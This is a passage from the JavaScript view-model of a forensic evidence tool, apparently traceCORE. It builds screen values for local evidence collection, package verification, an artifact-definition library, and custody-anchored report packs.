      clSysLine: !clMac && !!clS && !!clS.OsVersion, clSysText: clS ? [clS.OsVersion, clS.Journal ? 'journal ' + clS.Journal : '', clS.SELinux && clS.SELinux !== 'not present' ? 'SELinux ' + clS.SELinux : '', clS.AppArmor && clS.AppArmor !== 'not present' ? 'AppArmor ' + clS.AppArmor : '', clS.TimeZone ? 'zone ' + clS.TimeZone : ''].filter(function (x) { return x; }).join(' · ') : '',
      clExaminer: clS ? clS.Examiner : '', clAuthority: clS && clS.Authority ? clS.Authority : '(none recorded for this matter)',
      clRecheck: function () { self.clLoad(); }, clRecheckLabel: clMac ? 'Check this Mac again' : 'Check this computer again',
      clCantStart: !clS || !!clS.OnTarget || !!s.clStarting,
      clStart: function () { var users = clUsersList.filter(clUserOn).map(function (u) { return u.Name; }); self.clStartRun({ Profile: clProf, LogDays: clDays, Users: users, Live: clLiveOn, Private: !!s.clPriv, Admin: clAdminOn }); },
      clRunOn: clView === 'running' && !!clSt,
      clRunHead: clSt ? (clSt.Stage === 'starting' ? (clSt.Admin ? 'Waiting for the administrator password…' : 'Starting…') : (clSt.Stage === 'seal' ? 'Sealing the package' : (clStageIdx === 1 ? 'Files: ' : 'Sources: ') + clSt.Done + ' of ' + clSt.Count)) : '',
      clElapsed: clSt ? Math.floor(clSt.Seconds / 60) + ' min ' + (clSt.Seconds % 60) + ' s so far' : '',
      clBar: 'display: block; height: 100%; border-radius: 999px; background: #0a6cdb; width: ' + (clSt && clSt.Count ? Math.round(clSt.Done / clSt.Count * 100) : 3) + '%;',
      clStages: clStageNames.map(function (n, i) { var st = clStageIdx === undefined ? 'Waiting' : (i < clStageIdx ? 'Done' : (i === clStageIdx ? 'Running' : 'Waiting')); var c = { Done: ['#e5f4e4', '#1d6b27'], Running: ['#e8f1fc', '#0a6cdb'], Waiting: ['#f4f4f6', '#8e8e93'] }[st];
        return { label: n[1], state: st, chip: 'font-size: 11px; font-weight: 600; padding: 2px 9px; border-radius: 999px; background: ' + c[0] + '; color: ' + c[1] + ';' }; }),
      clRecent: clRecentList.map(function (r) { var c = clChip(r.Status); return { name: r.Name, chip: c.style, label: c.label }; }),
      clNoRecent: clRecentList.length === 0, clWaitText: clSt && clSt.Admin ? 'The system asks for the administrator password; the collection starts after it is given.' : 'Starting the collector…',
      clStop: function () { self.clStopRun(); }, clStopping: !!(clSt && clSt.Stopping), clStopLabel: clSt && clSt.Stopping ? 'Stopping…' : 'Stop',
      clFailOn: clView === 'failed', clFailText: s.clFail || '', clAgain: function () { self.clAgainRun(); },
      clDoneOn: clView === 'done' && !!clR,
      clDoneText: clR ? clR.Files + ' files (' + (clR.MB >= 1 ? clR.MB + ' MB' : Math.max(1, Math.round((clR.Bytes || 0) / 1024)) + ' KB') + ') match the manifest; custody log sealed. Package ' + String(clR.ManifestSha256 || '').slice(0, 8) + '…' + String(clR.ManifestSha256 || '').slice(-7) + ' is in ' + clR.CaseName + ', read-only.' + (clR.Cancelled ? ' The collection was stopped early; the package holds what was copied before that.' : '') : '',
      clStats: [['collected', 'collected'], ['partial', 'partial'], ['denied', 'denied'], ['absent', 'not on this ' + clPlace], ['skipped', 'skipped by scope']].map(function (k) { var n = clCounts[k[0]] || 0; return { n: n, label: k[1], style: 'display: block; font-size: 22px; line-height: 28px;' + (k[0] === 'denied' && n ? ' color: #a1261c;' : '') }; }),
      clHasDenied: clDeniedList.length > 0, clDeniedNames: clDeniedList.map(function (d) { return d.Name; }).join(', '),
      clDeniedWhy: clR && clR.FdaDenied ? 'macOS refused them because traceCORE does not have Full Disk Access. Grant it and collect again to add them; this package stays as it is.' : 'The system refused them' + (clR && clR.Os === 'linux' ? ' (they need administrator rights, or the adm / systemd-journal group)' : '') + '. Collect again with administrator rights to add them; this package stays as it is.',
      clHasPartial: clPartialList.length > 0, clPartialText: clPartialList.map(function (p) { var w = String(p.Why || '').split('. ')[0].split(' (')[0].split(';')[0].replace(/\.$/, ''); return p.Name + (w ? ': ' + w.charAt(0).toLowerCase() + w.slice(1) : ''); }).join('; ') + '.',
      clToTimeline: function () { self.go('case'); }, clToCases: function () { self.go('cases'); }, clOpenFolder: function () { self.clFolder(); }
    };
    var exV = exView(s.exRes) || { rows: [], problems: [] }, exDl = s.exDlg || null, exD = exDl && exDl.res ? exView(exDl.res) : null;
    var exVals = {
      isUnavail: s.screen === 'unavail', unName: unU ? unU.Name : '', unOs: capOs ? capOs.OsName : '', unWhy: unU ? unU.Why : '', unInstead: unU ? unU.Instead : '', unHere: unU ? unU.Here : '', unThis: capSys,
      unShowWorks: !!s.unWorks, unToggleWorks: function () { self.setState({ unWorks: !self.state.unWorks }); },
      unWorks: 'Works here as on Windows: Cases (with exchange packages), the case timeline, findings, the evidence timeline, email check, the artifact library, verify evidence, reports, updates, diagnostics and settings.',
      capBand: !!capOs, capSys: capSys, capBandText: capOs ? 'Cases, timelines, findings, reports and email checks work here as on Windows. ' + capN + ' read a running Windows PC and are greyed out; to collect from this computer, use Collect from this computer.' : '',
      isVerify: s.screen === 'verify', exLast: s.exRes ? 'Last checked: ' + s.exRes.Path : 'Nothing checked yet.', exBusy: !!s.exBusy, exHasErr: !!s.exErr, exErr: s.exErr || '', exHas: !!s.exRes && !s.exBusy, exV: exV,
      exPickFolder: function () { self.exPick('folder'); }, exPickZip: function () { self.exPick('zip'); }, exAddFromVerify: function () { self.exAddFromVerify(); }, exSave: function () { self.exSave(); },
      exDlgOn: !!exDl, exDlgIsAdd: !!exDl && exDl.mode === 'add', exDlgIsExport: !!exDl && exDl.mode === 'export',
      exDlgKind: exDl ? (exDl.mode === 'add' ? 'ADD EXCHANGE PACKAGE' : 'EXPORT RUN AS PACKAGE') : '', exDlgTitle: exDl ? (exDl.mode === 'add' ? (exDl.res ? exDl.res.Name : 'Checking the package…') : (exDl.runName || '')) : '',
      exD: exD || { rows: [], problems: [] }, exDlgNote: exD && exD.ok ? 'The package is copied into ' + (exDl.caseName || 'this case') + ', checked again there and kept read-only. The custody log records the manifest fingerprint.' : 'Nothing is copied from a package that does not verify.',
      exOut: exDl && exDl.out ? exDl.out : 'Choose a folder', exZip: !exDl || exDl.zip !== false, exRunSize: exDl && exDl.size ? exDl.size : 'counting…',
      exPickOut: function () { self.exPickOut(); }, exFlipZip: function () { self.setState({ exDlg: Object.assign({}, exDl, { zip: !(exDl.zip !== false) }) }); },
      exDlgHasErr: !!(exDl && exDl.err), exDlgErr: exDl ? exDl.err || '' : '', exDlgBusy: !!(exDl && exDl.busy),
      exDlgCanGo: !!exDl && (exDl.mode === 'export' ? !!exDl.out : !!(exD && exD.ok)), exDlgGoLabel: exDl ? (exDl.busy ? 'Working…' : exDl.mode === 'add' ? 'Add to ' + (exDl.caseName || 'this case') : 'Export') : '',
      exDlgCancelLabel: exDl && exDl.mode === 'add' && exD && !exD.ok ? 'Close' : 'Cancel', exDlgCancel: function () { self.setState({ exDlg: null }); },
      exDlgGo: function () { if (exDl.mode === 'add') { self.exAddConfirm(); } else { self.exExportGo(); } }
    };
    // ===== artifact library (7.5 B3). ALX: { info, pin, items (short rows), det(id) -> full definition or null, counts, error }
    var ALX = self.alModel ? self.alModel() : (function () {
      var nw = {}; AL_SAMPLE.newIds.forEach(function (i) { nw[i] = true; });
      var items = AL_SAMPLE.defs.map(function (d) { var w = (d.selectors || []).map(alSel); return { id: d.id, name: d.name, platform: d.platform, validation: d.validation, sensitivity: d.sensitivity, categories: d.categories || [], questions: d.questions || [], origin: d.origin, default_collect: !!d.default_collect, sel: w[0] || '', find: w.join(' ') + ' ' + (d.categories || []).join(' '), isNew: !!nw[d.id] }; });
      return { info: AL_SAMPLE.info, pin: AL_SAMPLE.pin, items: items, counts: AL_SAMPLE.counts, error: '', sample: true,
        det: function (id) { var d = AL_SAMPLE.defs.filter(function (x) { return x.id === id; })[0]; return d ? { Def: d, Where: (d.selectors || []).map(alSel) } : null; } };
    })();
    var AL_OS = { windows: 'Windows', macos: 'macOS', linux: 'Linux' };
    var AL_VAL = { 'fixture-tested': ['Fixture-tested', '#e5f4e4', '#1d6b27'], 'lab-validated': ['Lab-validated', '#e7f1fb', '#0858b3'], proposed: ['Proposed', '#f0efec', '#545456'], deprecated: ['Deprecated', '#fbebeb', '#a1261c'] };
    function alChip(t, bg, fg) { return { t: t, style: 'font-size: 11px; font-weight: 600; padding: 2px 9px; border-radius: 999px; white-space: nowrap; line-height: 18px; background: ' + bg + '; color: ' + fg + ';' }; }
    var alItems = ALX.items || [];
    var alHit = alItems.filter(function (d) {
      if (s.alOs && d.platform !== s.alOs) { return false; }
      if (s.alFq && d.questions.indexOf(s.alFq) < 0) { return false; }
      if (s.alFc && d.categories.indexOf(s.alFc) < 0) { return false; }
      if (s.alFs === 'tc' && d.origin !== 'traceCORE') { return false; }
      if (s.alFs === 'fa' && d.origin === 'traceCORE') { return false; }
      if (s.alFv && d.validation !== s.alFv) { return false; }
      if (s.alFd && d.default_collect !== (s.alFd === '1')) { return false; }
      if (s.alQ) { var hay = (d.id + ' ' + d.name + ' ' + d.find).toLowerCase(); if (s.alQ.toLowerCase().split(/\s+/).some(function (w) { return w && hay.indexOf(w) < 0; })) { return false; } }
      return true;
    }).sort(function (a, b) { var o = { 'fixture-tested': 0, 'lab-validated': 0, proposed: 2, deprecated: 3 }; return ((a.origin === 'traceCORE' ? 0 : 1) + (o[a.validation] || 0)) - ((b.origin === 'traceCORE' ? 0 : 1) + (o[b.validation] || 0)) || (a.id < b.id ? -1 : a.id > b.id ? 1 : 0); });
    var alN = s.alN || 50, alSelId = s.alSel || (alHit[0] ? alHit[0].id : '');
    var alRows = alHit.slice(0, alN).map(function (d) {
      var v = AL_VAL[d.validation] || AL_VAL.proposed, on = d.id === alSelId, ch = [];
      if (d.isNew) { ch.push(alChip('New since this case', '#e7f1fb', '#0858b3')); }
      if (d.sensitivity === 'secret') { ch.push(alChip('Restricted', '#fbebeb', '#a1261c')); } else if (d.sensitivity === 'restricted' || d.sensitivity === 'private-content') { ch.push(alChip('Sensitive', '#f9eeda', '#7a4b00')); }
      ch.push(alChip(AL_OS[d.platform] || d.platform, '#efedff', '#4b3aa8')); ch.push(alChip(v[0], v[1], v[2]));
      return { name: d.name, meta: d.id + (d.sel ? ' · ' + d.sel : ''), chips: ch, on: on, pick: function () { self.setState({ alSel: d.id }); if (self.alGet) { self.alGet(d.id); } },
        style: 'display: grid; grid-template-columns: minmax(0, 1fr) auto; gap: 12px; align-items: center; padding: 10px 8px; border: 0; border-bottom: 1px solid #f0f0f3; border-radius: 8px; text-align: left; width: 100%; color: #000000; ' + (on ? 'background: #e8f1fc;' : 'background: transparent;') };
    });
    var alD = alSelId && ALX.det ? ALX.det(alSelId) : null, alDef = alD ? alD.Def : null;
    var alCapT = '', alCapS = '';
    if (alDef) {
      if (alDef.sensitivity === 'secret') { alCapT = 'Restricted acquisition only. Never collected by default; credentials are never extracted.'; alCapS = '#fbebeb; color: #7a1d15'; }
      else if (alDef.platform !== 'windows') { alCapT = 'Not collected yet: the ' + AL_OS[alDef.platform] + ' collector comes in a later phase. Shown so you know where this evidence is kept.'; alCapS = '#f0efec; color: #3c3c43'; }
      else if (alDef.parser && alDef.collected_by) { alCapT = 'Collected and read by traceCORE (' + alDef.collected_by + '). Results appear in the timeline and reports.'; alCapS = '#e5f4e4; color: #174e1f'; }
      else if (alDef.default_collect) { alCapT = 'Collected and kept by traceCORE' + (alDef.collected_by ? ' (' + alDef.collected_by + ')' : '') + '; not interpreted yet.'; alCapS = '#e7f1fb; color: #0b3d75'; }
      else { alCapT = 'Location only: traceCORE does not collect this yet.'; alCapS = '#f0efec; color: #3c3c43'; }
    }
    var alQN = { 'who-accessed': 'Who used the computer', 'remote-control': 'Was it controlled remotely', 'document-activity': 'What happened to documents', 'external-storage': 'Were USB drives or other storage used', 'cloud-sign-ins': 'Cloud sign-ins', 'forwarding-changes': 'Email forwarding changes', exposure: 'What was exposed', 'incident-awareness': 'When the incident could be noticed', 'evidence-destruction': 'Was evidence destroyed', corroboration: 'Corroboration and contradiction' };
    var alCats = {}; alItems.forEach(function (d) { d.categories.forEach(function (c) { alCats[c] = (alCats[c] || 0) + 1; }); });
    var alMono = 'font: 12px/17px ui-monospace, Consolas, monospace; white-space: pre-line; overflow-wrap: anywhere;', alTxt = 'font-size: 13px; line-height: 18px; white-space: pre-line; overflow-wrap: anywhere;';
    var alDetRows = !alDef ? [] : [
      ['Where it is kept', (alD.Where || []).join('\n'), alMono],
      ['Answers', (alDef.questions || []).map(function (q) { return alQN[q] || q; }).join('; '), alTxt],
      ['Times it gives', (alDef.timestamps || []).map(function (t) { return t.meaning + ' (' + t.basis + ', ' + t.precision + ')'; }).join('\n'), alTxt],
      ['How it is read', String(alDef.adapter || '').replace(/_/g, ' ') + (alDef.parser ? ' → parser ' + (alDef.parser.id || alDef.parser) + ' ' + (alDef.parser.version || '') : ' (kept, not interpreted)'), alTxt],
      ['Needs', { admin: 'Administrator rights', root: 'Root', user: 'The user\'s own rights', none: 'Nothing special' }[alDef.privilege] || '', alTxt],
      ['Sensitivity', { normal: 'Normal', restricted: 'Sensitive: may hold personal activity', 'private-content': 'Private content (messages, documents)', secret: 'Secret: credentials or keys; restricted acquisition only' }[alDef.sensitivity] || '', alTxt],
      ['Kept for', { persistent: 'Until deleted', rotating: 'Rotates: older entries are overwritten', volatile: 'Only while the computer is running' }[alDef.volatility] || '', alTxt],
      ['Tested on', (alDef.fixtures || []).join('\n') || (alDef.origin !== 'traceCORE' ? 'Not tested by traceCORE' : ''), alTxt],
      ['Source', alDef.origin === 'traceCORE' ? 'traceCORE · ' + alDef.license : 'ForensicArtifacts project, ' + String(alDef.origin).split(':')[1] + ' · ' + alDef.license, alTxt],
      ['References', (alDef.citations || []).join('\n'), alMono]
    ].filter(function (r) { return r[1]; }).map(function (r) { return { k: r[0], v: r[1], style: r[2] }; });
    var alPinT = '';
    if (ALX.pin) {
      var pn = ALX.pin;
      alPinT = !pn.Version ? 'Open case ' + pn.Case + ' has not used definitions yet. They are pinned to it the first time it does (an incident trace or an evidence pack).'
        : pn.Same ? 'Open case ' + pn.Case + ' uses these definitions (' + pn.Version + ', pinned ' + String(pn.PinnedUtc).slice(0, 10) + ').'
        : 'Open case ' + pn.Case + ' uses definitions ' + pn.Version + ', pinned ' + String(pn.PinnedUtc).slice(0, 10) + '. A newer pack does not change this case; definitions marked "New since this case" were not used in it.';
    }
    var alSet = function (k) { return function (e) { var o = { alN: 50, alSel: '' }; o[k] = e.target.value; self.setState(o); }; };
    var alInfo = ALX.info || {};
    var alCnt = ALX.counts || { all: alItems.length };
    var alVals = {
      isLibrary: s.screen === 'library',
      alVer: alInfo.Version ? 'Version ' + alInfo.Version + ' · ' + alInfo.Count + ' definitions · ' + (alInfo.Source === 'fetched' ? 'signed update' : 'included with this build') + ', check ' + (alInfo.Checked || 'not run') + ' · content SHA-256 ' + String(alInfo.ContentSha256 || '').slice(0, 16) + '…' + (ALX.sample ? ' · sample of 17 shown in this mockup' : '') : 'Loading definitions…',
      alHasPin: !!alPinT, alPin: alPinT, alHasError: !!ALX.error, alError: ALX.error || '',
      alQ: s.alQ || '', alSetQ: alSet('alQ'), alFq: s.alFq || '', alSetFq: alSet('alFq'), alFc: s.alFc || '', alSetFc: alSet('alFc'), alFs: s.alFs || '', alSetFs: alSet('alFs'), alFv: s.alFv || '', alSetFv: alSet('alFv'), alFd: s.alFd || '', alSetFd: alSet('alFd'),
      alOsTabs: [['', 'All'], ['windows', 'Windows'], ['macos', 'macOS'], ['linux', 'Linux']].map(function (t) { var on = (s.alOs || '') === t[0]; var n = ALX.counts ? ALX.counts[t[0] || 'all'] : alItems.filter(function (d) { return !t[0] || d.platform === t[0]; }).length; return { label: t[1] + ' ' + n, on: on, style: seg(on), go: function () { self.setState({ alOs: t[0], alN: 50, alSel: '' }); } }; }),
      alQOpts: [{ v: '', n: 'Any question' }].concat(Object.keys(alQN).map(function (k) { return { v: k, n: alQN[k] }; })),
      alCOpts: [{ v: '', n: 'All categories' }].concat(Object.keys(alCats).sort().map(function (c) { return { v: c, n: c.replace(/-/g, ' ') + ' (' + alCats[c] + ')' }; })),
      alFiltered: !!(s.alQ || s.alOs || s.alFq || s.alFc || s.alFs || s.alFv || s.alFd),
      alClear: function () { self.setState({ alQ: '', alOs: '', alFq: '', alFc: '', alFs: '', alFv: '', alFd: '', alN: 50, alSel: '' }); },
      alCount: alHit.length + ' of ' + (ALX.sample ? alInfo.Count + ' definitions (sample)' : alItems.length + ' definitions') + (alN < alHit.length ? ' · showing ' + alN : '') + (alHit.length ? '' : '. No definition matches: try fewer filters.'),
      alRows: alRows, alHasMore: alN < alHit.length, alMore: function () { self.setState({ alN: alN + 50 }); },
      alHasDet: !!alDef, alDetKind: alDef ? alDef.id + ' · ' + (AL_OS[alDef.platform] || '').toUpperCase() : (alSelId ? 'LOADING' : ''), alDetTitle: alDef ? alDef.name : (alSelId ? '' : 'Choose a definition'),
      alDetChips: alDef ? [alChip((AL_VAL[alDef.validation] || AL_VAL.proposed)[0], (AL_VAL[alDef.validation] || AL_VAL.proposed)[1], (AL_VAL[alDef.validation] || AL_VAL.proposed)[2]), alDef.default_collect ? alChip('Collected by default', '#e7f1fb', '#0858b3') : alChip('Not collected by default', '#f0efec', '#545456')] : [],
      alCap: alCapT, alCapStyle: 'margin: 12px 18px 0; padding: 10px 12px; border-radius: 12px; font-size: 13px; line-height: 18px; background: ' + alCapS + ';',
      alCan: alDef ? alDef.establishes : '', alCannot: alDef ? alDef.limitations : '', alDetRows: alDetRows
    };
    var ws = s.screen === 'library' || s.screen === 'email' || s.screen === 'upd' || s.screen === 'cases' || s.screen === 'findings' || s.screen === 'remote' || s.screen === 'persist' || s.screen === 'timeline' || s.screen === 'coverage' || s.screen === 'compromise' || s.screen === 'import' || s.screen === 'm365' || (s.screen === 'settings' && (s.setTab === 'online' || s.setTab === 'itp')) || s.screen === 'itwiz';
    var shellVals = { mainWs: ws ? 'yes' : 'no', mainStyle: 'flex: 1; min-width: 0; min-height: 0; box-sizing: border-box; display: flex; flex-direction: column; ' + (ws ? 'overflow: hidden; padding: 0; gap: 0;' : 'overflow-y: auto; padding: 28px 32px; gap: 24px;'),
      setRootStyle: (s.setTab === 'online' || s.setTab === 'itp') ? 'flex: 1; min-height: 0; display: flex; flex-direction: column; gap: 16px; padding: 24px 28px; box-sizing: border-box;' : 'display: flex; flex-direction: column; gap: 20px;' };
    // H4b value names are unique; this map is merged last to preserve screen visibility.
    var rpP = s.rpPlan || {}, rpSecs = [].concat(s.rpSections || []), rpRed = [].concat(s.rpRedact || []);
    var rpDesc = { criminal: 'Police, FBI/IC3. Source index and custody first; findings with their records; no opinions on guilt.', civil: 'Issue chronology and numbered exhibits; statements kept apart from records.', insurance: 'Incident chronology, affected systems, documented losses, what is still unknown.', client: 'Plain language: what happened, what was done, what to do now.', examiner: 'Everything, unredacted, for the file.' };
    var rpNames = { summary: 'Summary', losses: 'Documented losses', chronology: 'Incident chronology', affected: 'Affected systems', findings: 'Findings', unknowns: 'Unknowns', sources: 'Source index and exhibits', custody: 'Custody log', collection: 'Collection', timeline: 'Full timeline' };
    function rpChip(bg, fg) { return 'font-size:11px;font-weight:600;padding:3px 9px;border-radius:999px;background:' + bg + ';color:' + fg + ';display:inline-block;'; }
    var rpCurrent = cmK && s.rpListFor === cmK.id, rpX = s.exRes, rpV = rpX && rpX.Result, rpVerify = !!(rpV && rpV.Kind === 'report pack'), rpProblems = rpVerify ? [].concat(rpV.Problems || []) : [];
    var rpChecks = [];
    function rpCheck(ok, text) { rpChecks.push({ icon: ok ? '✓' : '!', style: 'flex:none;width:18px;height:18px;border-radius:50%;text-align:center;font-style:normal;color:white;background:' + (ok ? '#1d8a2e' : '#c98a00') + ';', text: text }); }
    if (rpVerify) {
      rpCheck(rpV.Checked === rpV.Files && !rpProblems.some(function (p) { return ['changed','missing','extra','sums','unsafe-name'].indexOf(p.Code) >= 0; }), rpV.Checked + '/' + rpV.Files + ' files checked, each SHA-256 against manifest.json; missing and extra files checked.');
      var rpHash = rpV.ManifestSha256 || '';
      rpCheck(rpV.Anchored, rpV.Anchored ? 'manifest.json fingerprint ' + rpHash.slice(0, 4) + '…' + rpHash.slice(-4) + ' matches the custody entry “Report made” in the case (' + (rpV.Report || {}).Case + ', ' + String((rpV.AnchorEntry || {}).TimeUtc || '').replace(/ UTC$/, '') + ' UTC).' : (rpX.OpenCase ? 'No matching custody entry in the open case, or its custody chain did not verify.' : 'Open the case it came from to check the custody anchor.'));
      if (rpV.CustodyPresent) { rpCheck(!rpProblems.some(function (p) { return p.Code === 'custody'; }), 'Custody log in the pack: ' + rpV.CustodyEntries + ' entries; ' + (rpProblems.some(function (p) { return p.Code === 'custody'; }) ? 'chain did not verify.' : 'hash chain intact.')); }
      var rpNS = [].concat(rpV.ExhibitSources || []).length;
      if (rpNS || rpV.ExhibitsPresent) { rpCheck(rpV.OriginalSourcesOk === true && !rpProblems.some(function (p) { return p.Code.indexOf('exhibit-') === 0; }), rpNS + ' sources in the exhibit index: ' + (rpV.OriginalSourcesOk === true ? rpV.OriginalSourcesChecked + ' fingerprints match the matter’s original import records. ' : 'Original import fingerprints need the source case. ') + (rpV.ExhibitsPresent ? rpV.ExhibitsChecked + ' exhibit files checked against that index.' : 'No exhibit files in this redacted pack.')); }
      rpCheck(false, 'Not signed: 7.5 packs carry no signature. The custody entry outside the pack is the anchor.');
      if ([].concat(rpV.Redactions || []).length) { rpCheck(false, 'Redacted view: ' + [].concat(rpV.Redactions || []).length + ' kinds of redaction listed in redactions.json; the full data is in the case, not in this pack.'); }
    }
    var rpVals = {
      rpOn: !!s.rpOn && s.screen === 'cases', rpCrumb: s.rpCrumb || '', rpErr: s.rpErr || '', rpBusy: !!s.rpBusy,
      rpStart: function () { if (cmM && cmK) { self.rpStart(cmM, cmK); } }, rpCancel: function () { if (!s.rpBusy) { self.rpPlanSeq = (self.rpPlanSeq || 0) + 1; self.setState({ rpOn: false }); } },
      rpTypes: [].concat(rpP.Types || []).map(function (t) { return { name: t.Name, desc: rpDesc[t.Id] || t.For, selected: t.Id === rpP.Type, off: !!s.rpBusy, style: 'display:flex;flex-direction:column;gap:5px;text-align:left;padding:12px 14px;border-radius:14px;border:2px solid ' + (t.Id === rpP.Type ? '#0a6cdb;background:#f5f9ff;' : 'transparent;background:#fff;') + 'font-size:12px;line-height:17px;color:#3c3c43;', pick: function () { if (!s.rpBusy) { self.rpType(t.Id); } } }; }),
      rpTypeName: String(rpP.TypeName || '').toUpperCase(),
      rpSections: [].concat(rpP.Sections || []).map(function (x) { return { name: x.Name, what: x.What, on: rpSecs.indexOf(x.Id) >= 0, toggle: function () { self.rpToggle('rpSections', x.Id); } }; }),
      rpRedactions: [].concat(rpP.Redactions || []).map(function (x) { return { name: x.Name, on: rpRed.indexOf(x.Id) >= 0, toggle: function () { self.rpToggle('rpRedact', x.Id); } }; }),
      rpWarningsOn: [].concat(rpP.Warnings || []).length > 0, rpWarnings: [].concat(rpP.Warnings || []).join(' '),
      rpSummaryOn: !!s.rpSummaryOn, rpSummary: s.rpSummary || '', rpSummaryAsk: function () { self.setState({ rpSummaryOn: !s.rpSummaryOn }); }, rpSetSummary: function (e) { self.setState({ rpSummary: e.target.value }); },
      rpPreviewOn: !!s.rpPreview, rpPreview: function () { if (!s.rpBusy) { self.setState({ rpPreview: !s.rpPreview }); } },
      rpPreviewRows: [].concat(rpP.Sections || []).filter(function (x) { return rpSecs.indexOf(x.Id) >= 0; }).map(function (x) { return { name: x.Name, what: x.What }; }),
      rpPreviewRedact: rpRed.length ? 'Redactions: ' + [].concat(rpP.Redactions || []).filter(function (x) { return rpRed.indexOf(x.Id) >= 0; }).map(function (x) { return x.Name; }).join('; ') + '. Exhibit files will be left out.' : 'Unredacted. Exhibit files are included when the source index is selected.',
      rpMakeOff: !!s.rpBusy || !rpP.Type || !rpSecs.length, rpMakeLabel: s.rpBusy ? 'Working…' : 'Make report v' + (rpP.NextVersion || ''), rpMake: function () { self.rpMake(); },
      rpPanelOn: !!cmK && !cmK.sealed, rpLoading: !rpCurrent || !!s.rpLoading, rpListErr: rpCurrent ? s.rpListErr || '' : '', rpEmpty: rpCurrent && !s.rpLoading && !s.rpListErr && ![].concat(s.rpList || []).length,
      rpRows: rpCurrent ? [].concat(s.rpList || []).map(function (r) { var n = Number(r.Problems), good = !!r.Verified, anchorOnly = !good && n === 0 && !r.Anchored, color = { insurance: ['#e8f1fc','#0a6cdb'], criminal: ['#fff4e0','#7a4b00'], examiner: ['#ececf0','#636366'], civil: ['#efedff','#4b3aa8'], client: ['#e5f4e4','#14501c'] }[r.Type] || ['#ececf0','#636366']; return { made: r.Made + ' · v' + r.Version, type: r.TypeName, typeStyle: rpChip(color[0], color[1]), contents: [].concat(r.Sections || []).map(function (id) { return rpNames[id] || id; }).join(', ') + '. ' + r.Files + ' files. ' + ([].concat(r.Redactions || []).length ? 'Redacted: ' + [].concat(r.Redactions || []).join(', ') + '.' : 'Unredacted.'), check: good ? 'Verified · ' + r.Checked + '/' + r.Files + ' files' : anchorOnly ? 'Not anchored' : 'Not verified' + (n >= 0 ? ' · ' + n + ' problems' : ' · check failed'), checkStyle: rpChip(good ? '#e5f4e4' : anchorOnly ? '#fff4e0' : '#fbebeb', good ? '#14501c' : anchorOnly ? '#7a4b00' : '#a11b12'), open: function () { self.rpOpen(cmM, cmK, r); } }; }) : [],
      rpVerifyOn: rpVerify && !s.exBusy, rpVerifyName: rpX ? rpX.Name : '', rpVerifyChecks: rpChecks,
      rpVerifyTitle: rpVerify ? (!rpV.Ok ? 'Not verified – ' + rpProblems.length + ' problems' : rpV.Anchored ? 'Verified.' : 'Files verified, not anchored') : '',
      rpVerifyBanner: 'padding:14px 16px;border-radius:12px;font-weight:600;background:' + (rpV && !rpV.Ok ? '#fbebeb;color:#a11b12;' : rpV && rpV.Anchored ? '#e5f4e4;color:#14501c;' : '#fff4e0;color:#6b4200;'),
      rpVerifyProblems: rpProblems.map(function (p) { return { text: p.Item + ': ' + p.Text }; }), rpCommand: 'python3 verify-report.py "' + (rpX ? rpX.Name : '') + '"',
      rpCanCopy: !!(rpX && rpX.ReportName), rpCopyOff: !!s.rpCopyBusy, rpCopy: function () { self.rpCopy(); }, rpShowFolder: function () { if (rpX) { self.open(/\.zip$/i.test(rpX.Path) ? rpX.Path.replace(/[\\/][^\\/]+$/, '') : rpX.Path, true); } },
      cmShowDetail: !cmEmpty && !cmNewKind && !(s.ldOn && s.screen === 'cases') && !s.rpOn,
      exHas: !!s.exRes && !s.exBusy && !rpVerify
    };

    return Object.assign(exVals, clVals, xpVals, alVals, eVals, fVals, olVals, shellVals, uVals, drvVals, lkVals, cmVals, crVals, ivVals, ldVals, fdVals, itVals, raVals, peVals, tlVals, cvVals, cxVals, imVals, m3Vals, {
      internal: internal, windowTitle: titles[s.screen] + (internal ? ' - Internal edition' : ''),
      toast: s.toast, closeToast: function () { self.setState({ toast: '' }); },
      navMain: navMain, navMore: navMore,
      goUpdates: function () { self.go('upd'); }, homeUpd: (function () { var n = UPD.filter(function (u) { return (s.uInst[u[0]] || u[3]) !== u[4]; }).length; return n ? n + ' ready to install' : 'Up to date'; })(),
      goHome: function () { self.go('home'); }, goDiag: function () { self.go('diag'); }, goSettings: function () { self.go('settings', { setTab: 'components' }); },
      goComponents: function () { self.go('settings', { setTab: 'components', comp: 'sysinternals' }); },
      goUsbHowTo: function () { self.go('checks', { guideOpen: 'Setting up the dedicated flash drive' }); },
      openReadMe: function () { self.say(OTHER_NOTE + 'READ-ME.txt in Notepad.'); },
      openFolder: function () { if (s.screen === 'health' && self.hcOpen) { self.hcOpen('folder'); return; } if (s.screen === 'evidence' && self.evOpen) { self.evOpen('folder'); return; } if (s.screen === 'usage' && self.usOpen) { self.usOpen('folder'); return; } self.say(OTHER_NOTE + 'the folder in File Explorer.'); },
      isHome: s.screen === 'home', isHealth: s.screen === 'health', isUsage: s.screen === 'usage', isEvidence: s.screen === 'evidence', isCase: s.screen === 'case',
      isFraud: s.screen === 'fraud', isOffline: s.screen === 'offline', isChecks: s.screen === 'checks', isReports: s.screen === 'reports', isDiag: s.screen === 'diag', isSettings: s.screen === 'settings',
      repIntro: 'Everything is saved in the Reports and Cases folders on this drive. 7.2 opens the folder in File Explorer; this is a proposed in-app list.',
      homeSub: 'WORKSTATION-01 · everything runs from this drive; results are saved in its Reports folder', homeSigned: 'Signed by Elemental Enterprise · 58 files verified', driveFree: '112 GB of 128 GB', driveBar: 'width: 12%; height: 6px; border-radius: 999px; background: #0a6cdb;',
      fKitText: 'Forensic toolkit found in tools\\Forensic-Bundle. Its files are integrity-checked at the start of every run.', fFreeText: 'Free space on this drive: 112 GB · Administrator rights: yes.',
      tiles: tiles, recent: recent, versionShort: '7.5', versionText: internal ? '7.5 · internal edition' : '7.5 · public edition',
      sysShort: internal ? 'Included (internal)' : (s.linked.sysinternals ? 'Linked · 8 of 8' : 'Not linked'),

      // health
      hStart: s.health === 'start', hRunning: s.health === 'running', hResults: s.health === 'results',
      hcComputer: HX ? HX.computer : 'WORKSTATION-01', hcNote: HX ? HX.note : '', hcNoteShow: !!(HX && HX.note), hcHasLast: HX ? !!HX.lastLabel : true, hcLastLabel: HX ? HX.lastLabel : 'Open last results (Nov 21)',
      hcPctText: p + '%' + (HS && HS.left ? ' · ' + HS.left : ''), hcRunErr: !!(HS && HS.err), hcRunErrText: HS ? HS.err : '', hcCanStop: HS ? HS.state === 'running' : true, hcIsProto: !HX, hcEnded: !!(HS && HS.state !== 'running'),
